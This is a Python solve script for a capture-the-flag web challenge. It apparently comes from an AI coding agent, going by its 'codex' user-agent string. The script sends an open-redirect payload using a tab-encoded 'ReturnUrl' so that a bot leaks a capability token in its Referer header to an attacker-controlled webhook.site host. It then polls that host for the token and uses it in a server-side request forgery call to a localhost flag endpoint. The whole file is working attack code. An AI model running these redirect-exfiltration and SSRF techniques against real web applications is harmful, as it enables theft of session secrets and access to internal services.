#!/usr/bin/env python3
import base64
import json
import os
import re
import secrets
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("CHAL_BASE", "http://e2fa2d5b91cb42dcb097903c4734e2e10.chal2.teagod.tech:8002").rstrip("/")
WEBHOOK = "https://webhook.site"
FLAG_RE = re.compile(r"NHNC\{[^}]+\}")


def request(method, url, data=None, headers=None, timeout=10):
    body = None if data is None else data.encode()
    req = urllib.request.Request(url, data=body, headers=headers or {}, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def make_token():
    status, body = request("POST", f"{WEBHOOK}/token", timeout=10)
    if status not in (200, 201):
        raise RuntimeError(f"webhook token failed: {status} {body[:100]}")
    return json.loads(body)["uuid"]


def submit_payload(host, nonce):
    payload = f"/login?ReturnUrl=/%09/{host}/{nonce}"
    status, body = request("POST", BASE + "/submit", payload, {"User-Agent": "codex-webhook-solve/1.0"}, timeout=8)
    print(f"submit status={status} body={body!r} payload={payload}", flush=True)
    if status != 200 or "queued" not in body:
        raise RuntimeError("submit failed")


def b64url_json(value):
    pad = "=" * ((4 - len(value) % 4) % 4)
    return json.loads(base64.urlsafe_b64decode(value + pad).decode())


def poll_for_cap(token, nonce, deadline):
    api = f"{WEBHOOK}/token/{token}/requests?sorting=newest"
    while time.time() < deadline:
        status, body = request("GET", api, timeout=8)
        if status == 200:
            data = json.loads(body)
            for item in data.get("data", []):
                if nonce not in item.get("url", ""):
                    continue
                headers = {k.lower(): v for k, v in item.get("headers", {}).items()}
                refs = headers.get("referer") or headers.get("referrer") or []
                if isinstance(refs, str):
                    refs = [refs]
                for ref in refs:
                    qs = urllib.parse.parse_qs(urllib.parse.urlparse(ref.replace("\\u0026", "&")).query)
                    cap = (qs.get("cap") or [""])[0]
                    if cap:
                        packed = b64url_json(cap)
                        return packed["r"], cap, ref, item
        time.sleep(0.25)
    raise TimeoutError("no webhook callback with capability")


def fetch_flag(resource_path, cap):
    target = urllib.parse.quote("http://127.0.0.1:9000/flag", safe="")
    url = f"{BASE}{resource_path}?target={target}&cap={urllib.parse.quote(cap, safe='')}"
    status, body = request("GET", url, headers={"User-Agent": "codex-webhook-solve/1.0"}, timeout=8)
    print(f"resource status={status} body={body!r}", flush=True)
    match = FLAG_RE.search(body)
    if not match:
        raise RuntimeError("flag not found")
    return match.group(0)


def main():
    nonce = "codex-" + secrets.token_hex(6)
    token = make_token()
    host = f"{token}.webhook.site"
    print(f"webhook_host={host} nonce={nonce}", flush=True)
    submit_payload(host, nonce)
    resource_path, cap, ref, item = poll_for_cap(token, nonce, time.time() + 35)
    print(f"callback_url={item.get('url')} resource_path={resource_path} cap_len={len(cap)} referer={ref}", flush=True)
    flag = fetch_flag(resource_path, cap)
    print(flag, flush=True)


if __name__ == "__main__":
    main()
